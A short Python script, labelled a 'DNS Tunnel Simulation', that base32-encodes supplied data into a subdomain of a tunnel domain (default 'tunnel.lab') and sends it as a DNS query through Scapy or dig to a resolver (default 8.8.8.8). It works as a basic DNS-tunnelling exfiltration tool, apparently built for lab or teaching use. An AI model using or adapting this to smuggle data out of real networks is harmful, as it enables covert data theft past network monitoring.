#!/usr/bin/env python3

import base64
import argparse
import subprocess

from scapy.all import IP, UDP, DNS, DNSQR, sr1

# -----------------------------
# Argument Parser
# -----------------------------
parser = argparse.ArgumentParser(
    description="DNS Tunnel Generator"
)

parser.add_argument(
    "--data",
    required=True,
    help="Data to encode"
)

parser.add_argument(
    "--domain",
    default="tunnel.lab",
    help="Tunnel domain"
)

parser.add_argument(
    "--dns",
    default="8.8.8.8",
    help="DNS Server (default: 8.8.8.8)"
)

args = parser.parse_args()

# -----------------------------
# Base32 Encode
# -----------------------------
encoded = base64.b32encode(
    args.data.encode()
).decode()

encoded = encoded.rstrip("=")

query = f"{encoded.lower()}.{args.domain}"

print("\n==============================")
print(" DNS Tunnel Simulation")
print("==============================")

print("\n[Original Data]")
print(args.data)

print("\n[Base32 Encoded]")
print(encoded)

print("\n[DNS Tunnel Query]")
print(query)

# -----------------------------
# Send DNS Packet using Scapy
# -----------------------------
print("\n[+] Sending DNS packet using Scapy...")

try:

    packet = (
        IP(dst=args.dns)
        /
        UDP(dport=53)
        /
        DNS(
            rd=1,
            qd=DNSQR(qname=query)
        )
    )

    response = sr1(
        packet,
        timeout=2,
        verbose=0
    )

    if response:
        print("[+] DNS Response Received")
    else:
        print("[+] DNS Query Sent (No Response)")

except Exception as e:

    print("[!] Scapy Failed")
    print(e)

    print("\nTrying dig command...")

    subprocess.run([
        "dig",
        f"@{args.dns}",
        query
    ])

print("\nDNS Tunnel Simulation Complete")
